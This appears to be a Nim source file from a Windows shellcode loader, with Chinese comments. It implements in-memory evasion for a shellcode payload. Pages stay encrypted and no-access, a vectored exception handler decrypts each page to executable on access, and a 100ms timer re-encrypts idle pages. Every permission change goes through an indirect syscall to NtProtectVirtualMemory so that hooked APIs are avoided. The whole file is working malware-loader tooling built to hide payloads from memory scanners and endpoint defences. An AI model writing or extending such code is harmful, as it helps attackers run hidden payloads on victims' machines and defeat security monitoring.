# ══════════════════════════════════════════════════════════════════════════
#  memguard.nim —— 内存对抗（本方案的核心卖点）
#
#  规则（用户指定，代码严格照做）：
#  ① shellcode 常驻区默认 **密文 + PAGE_NOACCESS**
#  ② 每 100ms 扫一次：把"已经解密过、且超过 IDLE_MS 没被访问"的页
#     重新加密 + 改回 NOACCESS
#  ③ 执行流碰到哪一页，就由 VEH 现场解密那一页 + 临时给 RX
#  ④ **任意时刻都不存在 RWX**：只走 NA → RW → RX → RW → NA
#
#  页状态：0 = 密文 + NOACCESS，1 = 明文 + RX
# ══════════════════════════════════════════════════════════════════════════
import winim/lean
import ./common

const
  MAX_PAGES*   = 16384        # 64MB 载荷上限
  PAGE_BYTES*  = 4096'u
  RECYCLE_MS*  = 100          # 加密轮询周期（用户要求 100ms）
  IDLE_MS*     = 500          # 一页明文闲置多久后重新加密

var
  gBase: pointer
  gSize: uint
  gPages: uint32
  gState: array[MAX_PAGES, byte]      # 0=密文/NA  1=明文/RX
  gTick:  array[MAX_PAGES, uint32]    # 上次被访问的 tick
  gKey:   array[16, byte]
  gProtStub: pointer                  # NtProtectVirtualMemory 的间接 syscall 跳板
  gInited: bool
  gHits: uint32                       # 缺页次数（仅调试统计）

proc setProt(page: pointer, prot: uint32): bool =
  ## 全部改权限都走间接 syscall（不经过 kernelbase!VirtualProtect）
  var p = page
  var sz: uint = PAGE_BYTES
  var old: uint32
  {.cast(gcsafe).}:
    result = call6(gProtStub, CURRENT_PROC, cast[uint64](addr p),
                   cast[uint64](addr sz), uint64(prot),
                   cast[uint64](addr old), 0'u64) == 0

proc decryptPage(idx: uint32) =
  ## 现场解密一页：NA → RW → 解密 → RX
  let p = pAdd(gBase, uint(idx) * PAGE_BYTES)
  if not setProt(p, PAGE_RW): return
  cryptPage(p, idx, addr gKey)
  discard setProt(p, PAGE_RX)
  gState[idx] = 1
  gTick[idx] = uint32(GetTickCount())

proc encryptPage(idx: uint32) =
  ## 重新加密一页：RX → RW → 加密 → NA
  let p = pAdd(gBase, uint(idx) * PAGE_BYTES)
  if not setProt(p, PAGE_RW): return
  cryptPage(p, idx, addr gKey)
  discard setProt(p, PAGE_NA)
  gState[idx] = 0

proc guardVeh(info: ptr EXCEPTION_POINTERS): LONG {.stdcall.} =
  ## 缺页处理：落在载荷区就解密该页，然后让 CPU 重试那条指令
  let rec = info.ExceptionRecord
  if rec.ExceptionCode != 0xC000_0005'i32:     # EXCEPTION_ACCESS_VIOLATION
    return EXCEPTION_CONTINUE_SEARCH
  let faultAddr = cast[uint](rec.ExceptionInformation[1])
  if faultAddr < cast[uint](gBase) or faultAddr >= cast[uint](gBase) + gSize:
    return EXCEPTION_CONTINUE_SEARCH
  let idx = uint32((faultAddr - cast[uint](gBase)) div PAGE_BYTES)
  if idx >= gPages: return EXCEPTION_CONTINUE_SEARCH
  {.cast(gcsafe).}:
    decryptPage(idx)
    inc gHits
  EXCEPTION_CONTINUE_EXECUTION

proc guardTimer(inst: PTP_CALLBACK_INSTANCE, param: PVOID, timer: PTP_TIMER) {.stdcall.} =
  ## 每 100ms：把闲置超过 IDLE_MS 的明文页重新加密 + NOACCESS
  let now = uint32(GetTickCount())
  {.cast(gcsafe).}:
    var i = 0'u32
    while i < gPages:
      if gState[i] == 1 and (now - gTick[i]) > IDLE_MS:
        encryptPage(i)
      inc i

proc initGuard*(base: pointer, size: uint, stub: pointer, key: array[16, byte]): bool =
  ## 注册 VEH + 启动 100ms 定时器；此后该区域默认全是密文 + NOACCESS
  gBase = base
  gSize = size
  gPages = uint32((size + PAGE_BYTES - 1) div PAGE_BYTES)
  if gPages > MAX_PAGES: return false
  gProtStub = stub
  gKey = key
  var i = 0'u32
  while i < gPages:
    gState[i] = 0
    gTick[i] = 0
    inc i
  if AddVectoredExceptionHandler(1, guardVeh) == nil: return false
  let t = CreateThreadpoolTimer(guardTimer, nil, nil)
  if t == nil: return false
  # period=100ms，首次也 100ms 后触发
  SetThreadpoolTimer(t, nil, DWORD(RECYCLE_MS), 0)
  gInited = true
  true

proc guardHits*(): uint32 = gHits
